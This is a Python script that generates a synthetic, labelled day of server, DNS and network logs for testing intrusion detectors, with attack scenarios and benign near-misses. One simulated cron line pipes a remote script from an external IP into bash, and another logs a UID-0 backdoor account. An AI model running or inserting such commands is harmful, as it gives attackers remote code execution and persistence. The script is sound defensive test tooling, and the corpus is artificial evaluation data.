#!/usr/bin/env python3
"""Generate the labelled synthetic evaluation corpus.

Everything here is made up. The corpus is one simulated day on a small
network: a Linux server's auth.log, a dnsmasq query log, cron/systemd
syslog lines, and pre-normalized network flow records (ThreatScope has no
network log parser yet, so those records go into the pipeline as
NormalizedEvents, the same way the demo seeder feeds them).

Every record belongs to one scenario. A scenario is either an attack or
benign traffic, and lists the detectors that should fire on it. The benign
scenarios include near-misses on purpose: password typos, a misconfigured
script retrying a bad password, an admin mistyping a sudo password, page
loads that open many connections, hash-lookup DNS queries that look like
hex tunnels, and so on.

The output is deterministic for a given seed:

    python -m evals.generate_corpus            # writes evals/corpus/
    python -m evals.generate_corpus --check    # fails if the files differ

Log lines carry no year (syslog style). The parsers stamp the current year,
and the runner does the same for network records, so the corpus replays the
same way in any year.
"""

from __future__ import annotations

import argparse
import json
import random
import string
import sys
import uuid
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from pathlib import Path

SEED = 20261216
DAY = datetime(2026, 6, 10)  # only month/day/time are written out
HOST = "web01"
CORPUS_DIR = Path(__file__).resolve().parent / "corpus"
EVENTS_FILE = "events.jsonl"
SCENARIOS_FILE = "scenarios.json"

# Detector names used in labels. Rule IDs match ml/rules/detection.py;
# DNS_* and LOGIN_ANOMALY are the pipeline's model-based detectors.
DETECTORS = (
    "BRUTE_001",
    "USER_001",
    "PRIV_001",
    "SCAN_001",
    "EXFIL_001",
    "DNS_TUNNELING",
    "DNS_DGA",
    "LOGIN_ANOMALY",
)

_MONTHS = ("Jan", "Feb", "Mar", "Apr", "May", "Jun",
           "Jul", "Aug", "Sep", "Oct", "Nov", "Dec")

STAFF = ["alice", "bob", "carol", "dave", "erin", "frank", "grace", "heidi", "ivan", "judy"]
ADMINS = ["alice", "bob"]
STAFF_IP = {user: f"10.0.0.{100 + i}" for i, user in enumerate(STAFF)}
GUESSED_USERS = ["root", "admin", "test", "oracle", "ubuntu", "user", "postgres", "git",
                 "ftp", "guest", "pi", "deploy", "support", "mysql", "jenkins", "hadoop"]
DNS_CLIENTS = [STAFF_IP[u] for u in STAFF] + ["10.0.0.12", "10.0.0.40", "10.0.0.41",
                                               "10.0.0.60"]

POPULAR_DOMAINS = [
    "www.google.com", "mail.google.com", "fonts.gstatic.com", "fonts.googleapis.com",
    "api.github.com", "github.com", "objects.githubusercontent.com", "registry.npmjs.org",
    "pypi.org", "files.pythonhosted.org", "archive.ubuntu.com", "security.ubuntu.com",
    "deb.debian.org", "www.cloudflare.com", "login.microsoftonline.com",
    "outlook.office365.com", "teams.microsoft.com", "v10.events.data.microsoft.com",
    "slack.com", "wss-primary.slack.com", "zoom.us", "www.youtube.com", "i.ytimg.com",
    "en.wikipedia.org", "upload.wikimedia.org", "stackoverflow.com", "cdn.jsdelivr.net",
    "unpkg.com", "time.cloudflare.com", "ntp.ubuntu.com", "connectivity-check.ubuntu.com",
    "s3.amazonaws.com", "registry-1.docker.io", "auth.docker.io",
    "production.cloudflare.docker.com", "dl.google.com", "update.googleapis.com",
    "ocsp.digicert.com", "ocsp.pki.goog", "crl.globalsign.com", "news.ycombinator.com",
    "api.spotify.com", "spclient.wg.spotify.com", "gateway.icloud.com",
    "p32-caldav.icloud.com", "printer.lan", "nas.lan", "gitlab.internal.lan",
    "_ldap._tcp.dc._msdcs.corp.lan", "wpad.lan", "50.0.0.10.in-addr.arpa",
]


def stamp(t: datetime) -> str:
    """Syslog-style timestamp without a year, e.g. ``Jun 10 09:05:03``."""
    return f"{_MONTHS[t.month - 1]} {t.day:>2} {t:%H:%M:%S}"


@dataclass
class Corpus:
    rng: random.Random
    scenarios: dict[str, dict[str, object]] = field(default_factory=dict)
    records: list[tuple[datetime, int, dict[str, object]]] = field(default_factory=list)

    # -- scenario bookkeeping ---------------------------------------------

    def scenario(
        self,
        sid: str,
        *,
        attack: bool,
        expected: list[str],
        technique: str,
        description: str,
    ) -> str:
        assert sid not in self.scenarios, sid
        assert all(d in DETECTORS for d in expected), expected
        self.scenarios[sid] = {
            "id": sid,
            "attack": attack,
            "expected": expected,
            "technique": technique,
            "description": description,
        }
        return sid

    def _add(self, t: datetime, rec: dict[str, object]) -> None:
        self.records.append((t, len(self.records), rec))

    # -- record builders ----------------------------------------------------

    def line(self, src: str, t: datetime, sid: str, text: str) -> None:
        self._add(t, {"src": src, "scenario": sid, "line": f"{stamp(t)} {text}"})

    def sshd(self, t: datetime, sid: str, msg: str) -> None:
        self.line("auth", t, sid, f"{HOST} sshd[{self.rng.randint(1000, 65000)}]: {msg}")

    def sudo(self, t: datetime, sid: str, msg: str) -> None:
        self.line("auth", t, sid, f"{HOST} sudo: {msg}")

    def dns(self, t: datetime, sid: str, domain: str, client: str, qtype: str = "A") -> None:
        self.line("dns", t, sid, f"dnsmasq[817]: query[{qtype}] {domain} from {client}")

    def syslog(self, t: datetime, sid: str, proc: str, msg: str, pid: bool = True) -> None:
        tag = f"{proc}[{self.rng.randint(1000, 65000)}]" if pid else proc
        self.line("syslog", t, sid, f"{HOST} {tag}: {msg}")

    def net(
        self,
        t: datetime,
        sid: str,
        src_ip: str,
        dst_ip: str,
        dst_port: int,
        *,
        event_type: str = "flow",
        bytes_out: int | None = None,
        protocol: str = "tcp",
    ) -> None:
        rec: dict[str, object] = {
            "src": "network",
            "scenario": sid,
            "ts": stamp(t),
            "event_type": event_type,
            "source_ip": src_ip,
            "dest_ip": dst_ip,
            "dest_port": dst_port,
            "protocol": protocol,
        }
        if bytes_out is not None:
            rec["bytes_out"] = bytes_out
        self._add(t, rec)

    # -- small helpers ------------------------------------------------------

    def at(self, hour: float) -> datetime:
        return DAY + timedelta(seconds=round(hour * 3600))

    def jitter(self, t: datetime, lo: float, hi: float) -> datetime:
        return t + timedelta(seconds=self.rng.uniform(lo, hi))

    def ephemeral(self) -> int:
        return self.rng.randint(32768, 60999)

    def ext_ip(self) -> str:
        return (f"{self.rng.choice([5, 23, 45, 62, 77, 91, 103, 141, 176, 185, 193, 212])}."
                f"{self.rng.randint(1, 254)}.{self.rng.randint(1, 254)}."
                f"{self.rng.randint(1, 254)}")

    def hexstr(self, n: int) -> str:
        return "".join(self.rng.choice("0123456789abcdef") for _ in range(n))

    def failed(self, t: datetime, sid: str, user: str, ip: str, method: str = "password") -> None:
        invalid = "" if user in STAFF or user == "root" else "invalid user "
        if invalid:
            self.sshd(t, sid, f"Invalid user {user} from {ip} port {self.ephemeral()}")
        self.sshd(t, sid, f"Failed {method} for {invalid}{user} from {ip} "
                          f"port {self.ephemeral()} ssh2")

    def accepted(
        self, t: datetime, sid: str, user: str, ip: str, method: str = "publickey"
    ) -> None:
        self.sshd(t, sid, f"Accepted {method} for {user} from {ip} port {self.ephemeral()} ssh2")
        self.sshd(t, sid, f"pam_unix(sshd:session): session opened for user {user}"
                          f"(uid={1000 + len(user)}) by (uid=0)")


# ---------------------------------------------------------------------------
# Attack scenarios
# ---------------------------------------------------------------------------


def attacks(c: Corpus) -> None:
    rng = c.rng

    # --- credential attacks (BRUTE_001) ------------------------------------
    sid = c.scenario("atk-brute-fast", attack=True, expected=["BRUTE_001", "USER_001"],
                     technique="SSH brute force",
                     description="40 password guesses from one external IP in about 90s")
    ip, t = "185.220.101.34", c.at(3.2)
    for _ in range(40):
        t = c.jitter(t, 1.0, 3.5)
        c.failed(t, sid, rng.choice(GUESSED_USERS), ip)

    sid = c.scenario("atk-brute-then-success", attack=True, expected=["BRUTE_001"],
                     technique="SSH brute force with a successful guess",
                     description="25 guesses at root then an accepted password, same IP")
    ip, t = "91.240.118.172", c.at(11.6)
    for _ in range(25):
        t = c.jitter(t, 2.0, 5.0)
        c.failed(t, sid, "root", ip)
    c.accepted(c.jitter(t, 2, 4), sid, "root", ip, method="password")

    sid = c.scenario("atk-spray-single-ip", attack=True, expected=["BRUTE_001", "USER_001"],
                     technique="Password spraying from one IP",
                     description="One password tried against 16 accounts in about 4 minutes")
    ip, t = "45.155.205.99", c.at(14.1)
    for user in GUESSED_USERS:
        t = c.jitter(t, 8, 22)
        c.failed(t, sid, user, ip)

    sid = c.scenario("atk-brute-ipv6", attack=True, expected=["BRUTE_001", "USER_001"],
                     technique="SSH brute force over IPv6",
                     description="30 guesses from one IPv6 address in about 2 minutes")
    ip, t = "2a03:b0c0:3:d0::1b4f:6001", c.at(5.4)
    for _ in range(30):
        t = c.jitter(t, 2, 5)
        c.failed(t, sid, rng.choice(GUESSED_USERS), ip)

    sid = c.scenario("atk-brute-kbd-interactive", attack=True, expected=["BRUTE_001", "USER_001"],
                     technique="SSH brute force via PAM keyboard-interactive",
                     description="30 guesses logged as 'Failed keyboard-interactive/pam'")
    ip, t = "77.90.185.14", c.at(19.3)
    for _ in range(30):
        t = c.jitter(t, 2, 5)
        c.failed(t, sid, rng.choice(GUESSED_USERS), ip, method="keyboard-interactive/pam")
    c.sshd(c.jitter(t, 1, 2), sid, "error: maximum authentication attempts exceeded for "
                                   f"root from {ip} port {c.ephemeral()} ssh2 [preauth]")

    sid = c.scenario("atk-brute-collapsed", attack=True, expected=["BRUTE_001"],
                     technique="SSH brute force, rsyslog 'message repeated' collapsing",
                     description="36 guesses, but rsyslog folds runs of identical lines into "
                                 "'message repeated N times' lines")
    ip, t = "23.129.64.212", c.at(7.75)
    for _ in range(4):
        t = c.jitter(t, 3, 6)
        c.sshd(t, sid, f"Failed password for root from {ip} port 22 ssh2")
        t = c.jitter(t, 15, 25)
        c.sshd(t, sid, f"message repeated 8 times: [ Failed password for root from {ip} "
                       "port 22 ssh2]")

    sid = c.scenario("atk-spray-distributed", attack=True, expected=["BRUTE_001"],
                     technique="Distributed password spraying",
                     description="30 IPs, one or two guesses each, spread over 20 minutes")
    base = c.at(16.0)
    for _ in range(30):
        ip = c.ext_ip()
        for _ in range(rng.randint(1, 2)):
            c.failed(c.jitter(base, 0, 1200), sid, rng.choice(STAFF), ip)

    sid = c.scenario("atk-brute-slow", attack=True, expected=["BRUTE_001"],
                     technique="Low-and-slow SSH brute force",
                     description="One guess every 60-90s from one IP for 3 hours")
    ip, t = "141.98.11.27", c.at(20.5)
    while t < c.at(23.5):
        t = c.jitter(t, 60, 90)
        c.failed(t, sid, rng.choice(["root", "admin"]), ip)

    # --- privilege escalation (PRIV_001) ------------------------------------
    sid = c.scenario("atk-sudo-guess", attack=True, expected=["PRIV_001"],
                     technique="sudo password guessing on a compromised account",
                     description="Three failed sudo attempts by dave, then a root shell")
    t = c.at(2.6)
    for _ in range(3):
        t = c.jitter(t, 4, 9)
        c.sudo(t, sid, "pam_unix(sudo:auth): authentication failure; logname=dave uid=1004 "
                       "euid=0 tty=/dev/pts/3 ruser=dave rhost=  user=dave")
    c.sudo(c.jitter(t, 1, 2), sid, "   dave : 3 incorrect password attempts ; TTY=pts/3 ; "
                                   "PWD=/home/dave ; USER=root ; COMMAND=/bin/bash")
    t = c.jitter(t, 20, 40)
    c.sudo(t, sid, "pam_unix(sudo:auth): authentication failure; logname=dave uid=1004 "
                   "euid=0 tty=/dev/pts/3 ruser=dave rhost=  user=dave")
    c.sudo(c.jitter(t, 5, 10), sid, "   dave : TTY=pts/3 ; PWD=/home/dave ; USER=root ; "
                                    "COMMAND=/bin/bash")

    sid = c.scenario("atk-sudo-not-in-sudoers", attack=True, expected=["PRIV_001"],
                     technique="sudo attempts by an account with no sudo rights",
                     description="www-data (web shell) tries sudo three times and is refused")
    t = c.at(13.4)
    for cmd in ("/bin/sh", "/usr/bin/id", "/bin/bash"):
        t = c.jitter(t, 5, 15)
        c.sudo(t, sid, f"www-data : user NOT in sudoers ; TTY=unknown ; PWD=/var/www/html ; "
                       f"USER=root ; COMMAND={cmd}")

    # --- port scans (SCAN_001) ---------------------------------------------
    sid = c.scenario("atk-scan-fast", attack=True, expected=["SCAN_001"],
                     technique="Fast vertical TCP port scan",
                     description="1000 ports on one host in about 20s from an external IP")
    ip, t = "45.33.32.156", c.at(4.1)
    for port in rng.sample(range(1, 10000), 1000):
        t += timedelta(milliseconds=rng.randint(10, 30))
        c.net(t, sid, ip, "10.0.0.10", port, event_type="connection_attempt")

    sid = c.scenario("atk-scan-top100-internal", attack=True, expected=["SCAN_001"],
                     technique="Internal top-100 port scan (lateral movement)",
                     description="A workstation probes 100 common ports on the file server")
    t = c.at(15.2)
    for port in rng.sample(range(1, 1024), 100):
        t += timedelta(milliseconds=rng.randint(100, 400))
        c.net(t, sid, "10.0.0.107", "10.0.0.60", port, event_type="connection_attempt")

    sid = c.scenario("atk-scan-slow", attack=True, expected=["SCAN_001"],
                     technique="Slow port scan",
                     description="300 ports at one probe every ~6s (about 10 ports a minute)")
    ip, t = "193.32.162.5", c.at(1.0)
    for port in rng.sample(range(1, 5000), 300):
        t = c.jitter(t, 5, 7)
        c.net(t, sid, ip, "10.0.0.10", port, event_type="connection_attempt")

    sid = c.scenario("atk-scan-horizontal", attack=True, expected=["SCAN_001"],
                     technique="Horizontal sweep (one port, many hosts)",
                     description="Port 22 probed on 254 internal addresses in about 30s")
    ip, t = "62.204.41.88", c.at(9.9)
    for host in range(1, 255):
        t += timedelta(milliseconds=rng.randint(60, 180))
        c.net(t, sid, ip, f"10.0.0.{host}", 22, event_type="connection_attempt")

    # --- exfiltration (EXFIL_001) -----------------------------------------
    sid = c.scenario("atk-exfil-bulk", attack=True, expected=["EXFIL_001"],
                     technique="Bulk upload to an external host",
                     description="Workstation 10.0.0.105 uploads three 300-800 MB archives "
                                 "mid-afternoon")
    t = c.at(14.7)
    for _ in range(3):
        t = c.jitter(t, 30, 90)
        c.net(t, sid, "10.0.0.105", "103.224.182.9", 443,
              bytes_out=rng.randint(300_000_000, 800_000_000))

    sid = c.scenario("atk-exfil-cold-start", attack=True, expected=["EXFIL_001"],
                     technique="Bulk upload before any baseline exists",
                     description="Workstation 10.0.0.108 uploads 2 GB at 00:40, before it has "
                                 "sent much traffic that day")
    c.net(c.at(0.67), sid, "10.0.0.108", "176.123.4.10", 443, bytes_out=2_100_000_000)

    sid = c.scenario("atk-exfil-chunked", attack=True, expected=["EXFIL_001"],
                     technique="Exfiltration split into many normal-sized flows",
                     description="Workstation 10.0.0.103 sends 600 x ~40 KB flows to one "
                                 "external IP in 10 minutes")
    t = c.at(17.3)
    for _ in range(600):
        t += timedelta(milliseconds=rng.randint(500, 1500))
        c.net(t, sid, "10.0.0.103", "212.34.1.77", 443, bytes_out=rng.randint(30_000, 50_000))

    # --- DNS tunnelling and DGA -------------------------------------------
    sid = c.scenario("atk-dns-tunnel-hex", attack=True, expected=["DNS_TUNNELING"],
                     technique="DNS tunnel, hex-encoded labels (dnscat2-style)",
                     description="60 TXT queries with 32-60 hex chars in the first label")
    t = c.at(10.3)
    for _ in range(60):
        t = c.jitter(t, 1, 6)
        c.dns(t, sid, f"{c.hexstr(rng.randint(32, 60))}.tun.updates-sync.net", "10.0.0.106",
              "TXT")

    sid = c.scenario("atk-dns-tunnel-base32", attack=True, expected=["DNS_TUNNELING"],
                     technique="DNS tunnel, base32 labels (iodine-style)",
                     description="40 NULL queries with 50-char base32 first labels")
    t = c.at(21.1)
    alphabet = string.ascii_lowercase + "012345"
    for _ in range(40):
        t = c.jitter(t, 1, 4)
        label = "p" + "".join(rng.choice(alphabet) for _ in range(50))
        c.dns(t, sid, f"{label}.t.cloud-relay.org", "10.0.0.109", "NULL")

    sid = c.scenario("atk-dns-tunnel-short-labels", attack=True, expected=["DNS_TUNNELING"],
                     technique="DNS tunnel with payload split into short labels",
                     description="40 queries carrying 48 hex chars as four 12-char labels")
    t = c.at(12.8)
    for _ in range(40):
        t = c.jitter(t, 2, 6)
        payload = c.hexstr(48)
        labels = ".".join(payload[i:i + 12] for i in range(0, 48, 12))
        c.dns(t, sid, f"{labels}.x.sync-telemetry.net", "10.0.0.102", "TXT")

    sid = c.scenario("atk-dga-alnum", attack=True, expected=["DNS_DGA"],
                     technique="DGA, digit-heavy alphanumeric names",
                     description="50 lookups of random 12-22 char letter+digit domains")
    t = c.at(8.4)
    for _ in range(50):
        t = c.jitter(t, 1, 10)
        name = "".join(
            rng.choice(string.digits) if rng.random() < 0.5 else rng.choice(string.ascii_lowercase)
            for _ in range(rng.randint(12, 22))
        )
        c.dns(t, sid, f"{name}.{rng.choice(['com', 'net', 'org', 'info', 'biz'])}", "10.0.0.104")

    sid = c.scenario("atk-dga-letters", attack=True, expected=["DNS_DGA"],
                     technique="DGA, letters-only names",
                     description="50 lookups of random 10-16 letter domains")
    t = c.at(18.2)
    for _ in range(50):
        t = c.jitter(t, 1, 10)
        name = "".join(rng.choice(string.ascii_lowercase) for _ in range(rng.randint(10, 16)))
        c.dns(t, sid, f"{name}.{rng.choice(['com', 'net', 'info', 'ru'])}", "10.0.0.101")

    # --- login anomaly ----------------------------------------------------
    sid = c.scenario("atk-login-new-source", attack=True, expected=["LOGIN_ANOMALY"],
                     technique="Stolen credentials used from a new location at night",
                     description="carol, who only logs in from her workstation during office "
                                 "hours, logs in from an external IP at 03:12")
    c.accepted(c.at(3.2), sid, "carol", "203.0.113.50", method="password")

    sid = c.scenario("atk-login-new-source-2", attack=True, expected=["LOGIN_ANOMALY"],
                     technique="Stolen key used from a new location at night",
                     description="frank's key is used from an external IP at 23:40")
    c.accepted(c.at(23.67), sid, "frank", "198.18.7.41")

    # --- attacks no detector claims to cover --------------------------------
    sid = c.scenario("atk-persist-cron", attack=True, expected=[],
                     technique="Persistence via a malicious cron job",
                     description="root crontab entry that pipes a remote script to bash")
    t = c.at(2.75)
    while t < c.at(24):
        c.syslog(t, sid, "CRON", "(root) CMD (curl -fsSL http://176.123.4.10/u.sh | bash)")
        t += timedelta(minutes=30)

    sid = c.scenario("atk-persist-uid0-user", attack=True, expected=[],
                     technique="Backdoor account with UID 0",
                     description="useradd creates a second UID-0 account")
    t = c.at(2.72)
    c.line("auth", t, sid, f"{HOST} useradd[{rng.randint(1000, 65000)}]: new user: "
                           "name=sysupdate, UID=0, GID=0, home=/root, shell=/bin/bash, "
                           "from=/dev/pts/3")


# ---------------------------------------------------------------------------
# Benign scenarios
# ---------------------------------------------------------------------------


def workday_times(c: Corpus, n: int, start: float = 8.5, end: float = 18.0) -> list[datetime]:
    return sorted(c.at(c.rng.uniform(start, end)) for _ in range(n))


def benign(c: Corpus) -> None:
    rng = c.rng

    sid = c.scenario("ben-ssh-staff", attack=False, expected=[],
                     technique="Normal staff SSH logins",
                     description="Key-based logins from staff workstations in office hours")
    for user in STAFF:
        for t in workday_times(c, rng.randint(2, 5)):
            c.accepted(t, sid, user, STAFF_IP[user])

    sid = c.scenario("ben-ssh-automation", attack=False, expected=[],
                     technique="CI and config-management SSH",
                     description="deploy every 15 min from CI, ansible hourly")
    t = c.at(0.1)
    while t < c.at(24):
        c.accepted(c.jitter(t, 0, 20), sid, "deploy", "10.0.0.40")
        t += timedelta(minutes=15)
    t = c.at(0.5)
    while t < c.at(24):
        c.accepted(c.jitter(t, 0, 30), sid, "ansible", "10.0.0.41")
        t += timedelta(hours=1)

    sid = c.scenario("ben-ssh-typo", attack=False, expected=[],
                     technique="Password typos (near-miss for BRUTE_001)",
                     description="Users mistype their password once or twice, then log in")
    for _ in range(30):
        user = rng.choice(STAFF)
        ip = STAFF_IP[user] if rng.random() < 0.7 else "198.51.100.77"
        t = c.at(rng.uniform(8, 19))
        for _ in range(rng.randint(1, 2)):
            c.failed(t, sid, user, ip)
            t = c.jitter(t, 3, 12)
        c.accepted(t, sid, user, ip, method="password")

    sid = c.scenario("ben-ssh-office-nat", attack=False, expected=[],
                     technique="Many users behind one NAT address (near-miss for BRUTE_001)",
                     description="Branch office NAT: about 45 scattered failures over the day, "
                                 "worst 5 minutes has 6")
    nat = "198.51.100.20"
    for t in workday_times(c, 39):
        user = rng.choice(STAFF)
        c.failed(t, sid, user, nat)
        c.accepted(c.jitter(t, 5, 20), sid, user, nat, method="password")
    t = c.at(9.02)
    for _ in range(6):  # Monday-morning cluster after password rotation
        t = c.jitter(t, 20, 45)
        user = rng.choice(STAFF)
        c.failed(t, sid, user, nat)

    sid = c.scenario("ben-ssh-stale-password", attack=False, expected=[],
                     technique="Script retrying a stale password (near-miss for BRUTE_001)",
                     description="A backup script retries every 60s for 2 hours after a "
                                 "password change")
    t = c.at(6.0)
    while t < c.at(8.0):
        c.failed(t, sid, "backup", "10.0.0.60")
        t = c.jitter(t, 59, 61)

    sid = c.scenario("ben-sudo-admin", attack=False, expected=[],
                     technique="Admins using sudo normally",
                     description="alice and bob run sudo commands through the day")
    commands = ["/usr/bin/apt update", "/usr/bin/systemctl restart nginx",
                "/usr/bin/journalctl -u nginx", "/usr/bin/tail -f /var/log/syslog",
                "/usr/bin/docker ps", "/usr/sbin/ufw status"]
    for t in workday_times(c, 120):
        user = rng.choice(ADMINS)
        c.sudo(t, sid, f"   {user} : TTY=pts/{rng.randint(0, 4)} ; PWD=/home/{user} ; "
                       f"USER=root ; COMMAND={rng.choice(commands)}")

    sid = c.scenario("ben-sudo-monitoring", attack=False, expected=[],
                     technique="Monitoring agent with NOPASSWD sudo",
                     description="zabbix runs sudo -n smartctl every 5 minutes")
    t = c.at(0.0)
    while t < c.at(24):
        c.sudo(c.jitter(t, 0, 3), sid, "  zabbix : PWD=/ ; USER=root ; "
                                       "COMMAND=/usr/sbin/smartctl -H /dev/sda")
        t += timedelta(minutes=5)

    sid = c.scenario("ben-sudo-typo", attack=False, expected=[],
                     technique="Admin mistypes the sudo password once (near-miss for PRIV_001)",
                     description="One failed sudo password then success, 8 times in the day")
    for t in workday_times(c, 8):
        user = rng.choice(ADMINS)
        c.sudo(t, sid, f"pam_unix(sudo:auth): authentication failure; logname={user} "
                       f"uid=1000 euid=0 tty=/dev/pts/1 ruser={user} rhost=  user={user}")
        c.sudo(c.jitter(t, 4, 15), sid, f"   {user} : TTY=pts/1 ; PWD=/home/{user} ; "
                                        f"USER=root ; COMMAND={rng.choice(commands)}")

    sid = c.scenario("ben-syslog-cron", attack=False, expected=[],
                     technique="Routine cron and systemd activity",
                     description="cron.hourly, a php cron every 5 min, logrotate, timers")
    t = c.at(0.0)
    while t < c.at(24):
        c.syslog(t, sid, "CRON", "(www-data) CMD (php /var/www/html/cron.php >/dev/null)")
        t += timedelta(minutes=5)
    t = c.at(0.0)
    while t < c.at(24):
        c.syslog(c.jitter(t, 17 * 60, 17 * 60 + 2), sid, "CRON",
                 "(root) CMD (   cd / && run-parts --report /etc/cron.hourly)")
        c.syslog(c.jitter(t, 600, 1200), sid, "systemd", "Starting Clean php session files...",
                 pid=False)
        c.syslog(c.jitter(t, 1200, 1300), sid, "systemd", "phpsessionclean.service: "
                 "Succeeded.", pid=False)
        t += timedelta(hours=1)
    c.syslog(c.at(6.42), sid, "systemd", "Starting Rotate log files...", pid=False)
    c.syslog(c.at(6.43), sid, "systemd", "logrotate.service: Succeeded.", pid=False)

    # --- network ----------------------------------------------------------
    sid = c.scenario("ben-net-browsing", attack=False, expected=[],
                     technique="Workstation web traffic",
                     description="Outbound 443/80 flows from 10 workstations, heavier in "
                                 "office hours")
    for user in STAFF:
        ip = STAFF_IP[user]
        t = c.at(0.0)
        while t < c.at(24):
            busy = 8.5 <= (t - DAY).total_seconds() / 3600 <= 18
            t += timedelta(seconds=rng.expovariate(1 / (90 if busy else 1500)))
            if t >= c.at(24):
                break
            c.net(t, sid, ip, c.ext_ip(), 443 if rng.random() < 0.9 else 80,
                  bytes_out=int(rng.lognormvariate(8.0, 0.8)))

    sid = c.scenario("ben-net-page-burst", attack=False, expected=[],
                     technique="Page loads that open many connections (near-miss for SCAN_001)",
                     description="Five bursts of 80-150 connections to 443 within a minute")
    for _ in range(5):
        user = rng.choice(STAFF)
        t = c.at(rng.uniform(9, 17))
        for _ in range(rng.randint(80, 150)):
            c.net(c.jitter(t, 0, 50), sid, STAFF_IP[user], c.ext_ip(), 443,
                  bytes_out=int(rng.lognormvariate(7.0, 0.6)))

    sid = c.scenario("ben-net-healthchecks", attack=False, expected=[],
                     technique="Monitoring checks 30 service ports (near-miss for SCAN_001)",
                     description="10.0.0.5 checks 30 ports on the app server every minute "
                                 "for 2 hours")
    ports = rng.sample(range(8000, 9000), 30)
    t = c.at(10.0)
    while t < c.at(12.0):
        for port in ports:
            c.net(c.jitter(t, 0, 2), sid, "10.0.0.5", "10.0.0.10", port,
                  event_type="connection_attempt")
        t += timedelta(minutes=1)

    sid = c.scenario("ben-net-backup", attack=False, expected=[],
                     technique="Hourly incremental backups",
                     description="10.0.0.60 sends 80-150 MB to the backup server every hour")
    t = c.at(0.2)
    while t < c.at(24):
        c.net(c.jitter(t, 0, 120), sid, "10.0.0.60", "10.0.0.200", 873,
              bytes_out=rng.randint(80_000_000, 150_000_000))
        t += timedelta(hours=1)

    sid = c.scenario("ben-net-git-push", attack=False, expected=[],
                     technique="Large git push (near-miss for EXFIL_001)",
                     description="A developer pushes 45 MB to GitHub from a workstation that "
                                 "normally sends small flows")
    c.net(c.at(16.4), sid, "10.0.0.109", "140.82.112.3", 443, bytes_out=45_000_000)

    # --- DNS --------------------------------------------------------------
    sid = c.scenario("ben-dns-normal", attack=False, expected=[],
                     technique="Everyday DNS lookups",
                     description="Popular and internal domains from all clients")
    for _ in range(7000):
        hour = rng.uniform(8, 18.5) if rng.random() < 0.85 else rng.uniform(0, 24)
        c.dns(c.at(hour), sid, rng.choice(POPULAR_DOMAINS), rng.choice(DNS_CLIENTS),
              rng.choice(["A", "A", "A", "AAAA", "HTTPS"]))

    sid = c.scenario("ben-dns-cdn", attack=False, expected=[],
                     technique="CDN and cloud hostnames with random-looking labels "
                               "(near-miss for DNS_DGA / DNS_TUNNELING)",
                     description="CloudFront, Akamai, googlevideo, EC2 and UUID tenant names")
    alnum = string.ascii_lowercase + string.digits
    for _ in range(600):
        kind = rng.randrange(5)
        if kind == 0:
            name = "d" + "".join(rng.choice(alnum) for _ in range(13)) + ".cloudfront.net"
        elif kind == 1:
            name = f"e{rng.randint(1000, 99999)}.{rng.choice(['a', 'b', 'dscx'])}.akamaiedge.net"
        elif kind == 2:
            name = (f"rr{rng.randint(1, 8)}---sn-"
                    + "".join(rng.choice(alnum) for _ in range(8)) + ".googlevideo.com")
        elif kind == 3:
            octets = "-".join(str(rng.randint(1, 254)) for _ in range(4))
            name = f"ec2-{octets}.compute-1.amazonaws.com"
        else:
            name = f"{uuid.UUID(int=rng.getrandbits(128), version=4)}.tenants.saas-example.com"
        c.dns(c.at(rng.uniform(7, 20)), sid, name, rng.choice(DNS_CLIENTS))

    sid = c.scenario("ben-dns-hash-lookups", attack=False, expected=[],
                     technique="Malware-hash reputation lookups over DNS "
                               "(near-miss for DNS_TUNNELING)",
                     description="Mail server checks attachment MD5s against Team Cymru's "
                                 "hash registry")
    for _ in range(30):
        c.dns(c.at(rng.uniform(8, 18)), sid, f"{c.hexstr(32)}.malware.hash.cymru.com",
              "10.0.0.12", "TXT")


def later_scenarios(c: Corpus) -> None:
    """Scenarios added after the first release of the corpus.

    They draw from their own random stream so the records generated above
    stay byte-for-byte the same.
    """
    rng = c.rng

    sid = c.scenario("atk-exfil-ramp", attack=True, expected=["EXFIL_001"],
                     technique="Exfiltration that ramps up gradually",
                     description="Workstation 10.0.0.104 uploads to one external IP every "
                                 "~2 minutes for 2 hours, each flow about 15% bigger than the "
                                 "last (6 KB growing to about 26 MB)")
    t, size = c.at(13.5), 6_000.0
    for _ in range(60):
        t = c.jitter(t, 100, 140)
        size *= 1.15
        c.net(t, sid, "10.0.0.104", "185.177.59.21", 443,
              bytes_out=int(size * rng.uniform(0.95, 1.05)))


def build(seed: int = SEED) -> Corpus:
    corpus = Corpus(rng=random.Random(seed))
    attacks(corpus)
    benign(corpus)
    corpus.rng = random.Random(seed + 1)
    later_scenarios(corpus)
    return corpus


def render(corpus: Corpus) -> tuple[str, str]:
    """Return (events.jsonl text, scenarios.json text)."""
    ordered = sorted(corpus.records, key=lambda r: (r[0], r[1]))
    counts: dict[str, int] = dict.fromkeys(corpus.scenarios, 0)
    lines = []
    for _, _, rec in ordered:
        counts[str(rec["scenario"])] += 1
        lines.append(json.dumps(rec, sort_keys=True))
    scenarios = [
        {**meta, "records": counts[sid]} for sid, meta in corpus.scenarios.items()
    ]
    events_text = "\n".join(lines) + "\n"
    scenarios_text = json.dumps(
        {"seed": SEED, "scenarios": scenarios}, indent=2
    ) + "\n"
    return events_text, scenarios_text


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--out", type=Path, default=CORPUS_DIR)
    parser.add_argument("--check", action="store_true",
                        help="verify the files on disk match a fresh build")
    args = parser.parse_args(argv)

    corpus = build()
    events_text, scenarios_text = render(corpus)
    targets = {args.out / EVENTS_FILE: events_text, args.out / SCENARIOS_FILE: scenarios_text}

    if args.check:
        stale = [p for p, text in targets.items()
                 if not p.exists() or p.read_text(encoding="utf-8") != text]
        for p in stale:
            print(f"out of date: {p}", file=sys.stderr)
        return 1 if stale else 0

    args.out.mkdir(parents=True, exist_ok=True)
    for path, text in targets.items():
        path.write_text(text, encoding="utf-8", newline="\n")
    n_events = events_text.count("\n")
    print(f"wrote {n_events} records and {len(corpus.scenarios)} scenarios to {args.out}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
